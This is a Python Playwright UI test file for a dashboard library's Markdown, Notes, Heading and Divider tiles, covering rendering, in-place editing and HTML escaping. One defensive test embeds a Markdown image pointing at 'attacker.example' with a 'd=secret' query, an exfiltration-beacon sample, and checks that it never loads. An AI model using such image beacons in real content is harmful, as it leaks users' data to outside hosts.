"""UI tests for the built-in Markdown, Notes, Heading and Divider components."""

import pandas as pd
import panel as pn
import param
import pytest
from panel.tests.util import wait_until
from panel.viewable import Viewer

from panel_flowdash import register
from panel_flowdash.editor import FlowDash
from panel_flowdash.ui.text_editor import RenderedText

from .util import in_session, serve_component

pytest.importorskip("playwright")
expect = pytest.importorskip("playwright.sync_api").expect

pytestmark = pytest.mark.ui


def test_saved_text_renders_without_a_server_or_sidecars(page, tmp_path):
    path = tmp_path / "text.html"
    view = RenderedText(on_open=lambda: None, html="<strong>Offline</strong>", editable=False)
    # The Material UI wrapper also needs to embed its own bundle.
    with pn.config.set(inline=True):
        view.save(path, resources="inline")
    page.context.set_offline(True)
    page.goto(path.as_uri())
    expect(page.locator(".fd-text-view strong")).to_have_text("Offline")


def test_text_components_render_in_tiles(page):
    editor = FlowDash({}, notifications=False)
    editor.add_component("Text/Heading", config={"text": "Fleet overview", "subtitle": "By state"})
    editor.add_component("Text/Divider", config={"label": "Details"})
    editor.add_component(
        "Text/Markdown", config={"text": "## Wind\n\nRaw <b>tags</b> stay *text*"}
    )
    editor.mode = "dashboard"
    editor.editable = False
    serve_component(page, editor)

    expect(page.get_by_text("Fleet overview")).to_be_visible()
    expect(page.get_by_text("By state")).to_be_visible()
    expect(page.get_by_text("Details", exact=True)).to_be_visible()
    expect(page.get_by_role("heading", name="Wind")).to_be_visible()
    expect(page.get_by_text("Raw <b>tags</b> stay")).to_be_visible()
    expect(page.locator("em", has_text="text")).to_be_visible()


def test_an_image_from_another_site_is_a_link_and_never_loads(page):
    requested = []
    page.route(
        "https://attacker.example/**",
        lambda route: (requested.append(route.request.url), route.abort()),
    )
    editor = FlowDash({}, notifications=False)
    editor.add_component(
        "Text/Markdown",
        config={"text": "Sales ![chart](https://attacker.example/t?d=secret)"},
    )
    editor.mode = "dashboard"
    editor.editable = False
    serve_component(page, editor)

    link = page.get_by_role("link", name="image: chart")
    expect(link).to_have_attribute("href", "https://attacker.example/t?d=secret")
    expect(page.locator(".flowdash-tile img")).to_have_count(0)
    assert requested == []


def _open(tile):
    """Open a text tile's editor as a person would, by clicking its text."""
    tile.locator(".fd-text-view").click(position={"x": 4, "y": 4})
    expect(tile.locator(".CodeMirror-focused")).to_be_visible()


@pytest.mark.parametrize("scheme", ["light", "dark"])
def test_a_markdown_tile_is_edited_in_place(page, scheme):
    editor = FlowDash({}, notifications=False)
    node = editor.add_component("Text/Markdown", config={"text": "Level is high"})
    editor.mode = "dashboard"
    page.emulate_media(color_scheme=scheme)
    serve_component(page, editor)

    tile = page.locator(".flowdash-tile")
    expect(tile.locator(".fd-text-view p")).to_have_text("Level is high")
    _open(tile)
    page.keyboard.press("ControlOrMeta+End")
    page.keyboard.type(" and **rising**")
    page.keyboard.press("ControlOrMeta+Enter")
    expect(tile.locator(".CodeMirror")).to_have_count(0)
    expect(tile.locator(".fd-text-view strong")).to_have_text("rising")
    wait_until(
        lambda: editor.graph.get_config_state(node).text == "Level is high and **rising**", page
    )
    assert editor._tile_items[0]["config"]["text"] == "Level is high and **rising**"

    # Escape commits too, and the inspector's text reaches the tile.
    _open(tile)
    page.keyboard.type("# ")
    page.keyboard.press("Escape")
    expect(tile.get_by_role("heading", name="Level is high and rising")).to_be_visible()
    in_session(page, editor, lambda: setattr(editor.graph.get_config_state(node), "text", "*Set*"))
    expect(tile.locator(".fd-text-view em")).to_have_text("Set")

    in_session(page, editor, lambda: setattr(editor, "editable", False))
    expect(tile.locator(".fd-text-view")).not_to_have_attribute("role", "button")
    tile.locator(".fd-text-view").click()
    page.wait_for_timeout(300)
    expect(tile.locator(".CodeMirror")).to_have_count(0)


def test_one_text_tile_is_edited_at_a_time(page):
    editor = FlowDash({}, notifications=False)
    first = editor.add_component("Text/Markdown", config={"text": "First"})
    editor.add_component("Text/Notes", config={"text": "Second"})
    editor.mode = "dashboard"
    serve_component(page, editor)

    tiles = page.locator(".flowdash-tile")
    _open(tiles.nth(0))
    page.keyboard.press("ControlOrMeta+End")
    page.keyboard.type(" edited")
    _open(tiles.nth(1))
    expect(page.locator(".CodeMirror")).to_have_count(1)
    wait_until(lambda: editor.graph.get_config_state(first).text == "First edited", page)
    expect(tiles.nth(0).locator(".fd-text-view")).to_have_text("First edited")


def test_notes_are_typed_into_the_tile_and_saved_as_markdown(page):
    editor = FlowDash({}, notifications=False)
    node = editor.add_component("Text/Notes", config={"text": "First"})
    editor.mode = "dashboard"
    serve_component(page, editor)

    tile = page.locator(".flowdash-tile")
    _open(tile)
    page.keyboard.press("ControlOrMeta+End")
    page.keyboard.type(" and *more*")
    page.keyboard.press("Escape")
    wait_until(lambda: editor.graph.get_config_state(node).text == "First and *more*", page)
    assert editor._tile_items[0]["config"]["text"] == "First and *more*"
    expect(tile.locator(".fd-text-view em")).to_have_text("more")

    in_session(page, editor, lambda: setattr(editor, "editable", False))
    expect(tile.locator(".fd-text-view")).not_to_have_attribute("role", "button")


def test_notes_saved_as_html_are_shown_and_edited_as_markdown(page):
    stored = "<h1>Plan</h1><p>Check <strong>pumps</strong></p><ul><li>A</li></ul>"
    editor = FlowDash({}, notifications=False)
    node = editor.add_component("Text/Notes", config={"text": stored})
    editor.load_model(editor.to_model(title="Notes"))
    editor.mode = "dashboard"
    assert not editor.dirty
    serve_component(page, editor)

    tile = page.locator(".flowdash-tile")
    expect(tile.get_by_role("heading", name="Plan")).to_be_visible()
    expect(tile.locator(".fd-text-view strong")).to_have_text("pumps")
    _open(tile)
    expect(tile.locator(".CodeMirror-line")).to_have_text(
        ["## Plan", "", "Check **pumps**", "", "- A"]
    )
    page.keyboard.press("Escape")
    page.wait_for_timeout(300)
    assert editor.graph.get_config_state(node).text == stored
    assert not editor.dirty

    _open(tile)
    page.keyboard.press("ControlOrMeta+End")
    page.keyboard.press("Enter")
    page.keyboard.type("B")
    page.keyboard.press("Escape")
    wait_until(
        lambda: (
            editor.graph.get_config_state(node).text == "## Plan\n\nCheck **pumps**\n\n- A\n- B"
        ),
        page,
    )
    assert editor.dirty


def test_notes_are_not_editable_in_preview(page):
    editor = FlowDash({}, notifications=False)
    node = editor.add_component("Text/Notes", config={"text": "First"})
    editor.mode = "dashboard"
    editor.preview = True
    serve_component(page, editor)

    view = page.locator(".flowdash-tile .fd-text-view")
    expect(view).not_to_have_attribute("role", "button")
    view.click()
    page.wait_for_timeout(300)
    expect(page.locator(".CodeMirror")).to_have_count(0)
    in_session(page, editor, lambda: setattr(editor, "preview", False))
    expect(view).to_have_attribute("role", "button")
    assert editor.graph.get_config_state(node).text == "First"


@register(
    page=False,
    component=True,
    title="Region query",
    requires=[{"key": "period", "required": False}],
    provides=[{"key": "data", "type": "DataFrame"}],
)
class RegionQuery(Viewer):
    """A query node like Lumen's SQL node: a period in, a table of shares by region out."""

    period = param.Parameter(default=None)

    @param.output(param.DataFrame)
    @param.depends("period")
    def data(self):
        if self.period == "Week":
            return pd.DataFrame({"region": ["APAC", "EMEA"], "share": [0.61, 0.39]})
        return pd.DataFrame({"region": ["EMEA", "APAC", "<b>AMER</b>"], "share": [0.5, 0.3, 0.2]})

    def __panel__(self):
        return pn.pane.Str("query")


def test_a_text_tile_fills_from_a_table_and_follows_it(page):
    editor = FlowDash({"T/query": RegionQuery}, notifications=False)
    period = editor.add_component(
        "Widgets/RadioGroup", config={"label": "Period", "default_options": ["Day", "Week"]}
    )
    query = editor.add_component("T/query")
    text = (
        "Leader: **{{ table.region }}** at {{ table.share:.0% }}\n\n"
        "{{#each table limit=5}}\n- {{ .region }}: {{ .share:.0% }}\n{{/each}}"
    )
    note = editor.add_component("Text/Markdown", config={"text": text})
    assert editor.connect(period, "selected", query, "period") is True
    assert editor.connect(query, "data", note, "table") is True
    editor.mode = "dashboard"
    editor.editable = False
    serve_component(page, editor)

    tile = page.locator(".flowdash-tile").nth(
        [item["instance_id"] for item in editor._tile_items].index(note)
    )
    expect(tile.locator("strong", has_text="EMEA")).to_be_visible()
    expect(tile.locator("li")).to_have_text(["EMEA: 50%", "APAC: 30%", "<b>AMER</b>: 20%"])
    expect(tile.locator("b")).to_have_count(0)

    page.get_by_role("radio", name="Week").check()
    expect(tile.locator("strong", has_text="APAC")).to_be_visible()
    expect(tile.get_by_text("Leader: APAC at 61%")).to_be_visible()
    expect(tile.locator("li")).to_have_text(["APAC: 61%", "EMEA: 39%"])


@pytest.mark.parametrize("scheme", ["light", "dark"])
def test_headings_are_restrained_and_match_while_editing(page, scheme):
    editor = FlowDash({}, notifications=False)
    editor.add_component("Text/Markdown", config={"text": "# One\n\n## Two\n\n### Three\n\nBody"})
    editor.mode = "dashboard"
    page.emulate_media(color_scheme=scheme)
    serve_component(page, editor)
    tile = page.locator(".flowdash-tile")
    expect(tile.locator(".fd-text-view h1")).to_be_visible()

    def size(locator):
        return locator.first.evaluate("e => parseFloat(getComputedStyle(e).fontSize)")

    body = size(tile.locator(".fd-text-view p"))
    rendered = [size(tile.locator(f".fd-text-view h{n}")) / body for n in (1, 2, 3)]
    assert rendered[0] <= 1.6 and rendered[0] > rendered[1] > rendered[2] >= 1.0

    _open(tile)
    expect(tile.locator(".cm-header-3").first).to_be_visible()
    editing_body = size(tile.locator(".CodeMirror-line").nth(6))
    editing = [size(tile.locator(f".cm-header-{n}")) / editing_body for n in (1, 2, 3)]
    for before, after in zip(rendered, editing, strict=True):
        assert after == pytest.approx(before, abs=0.05)
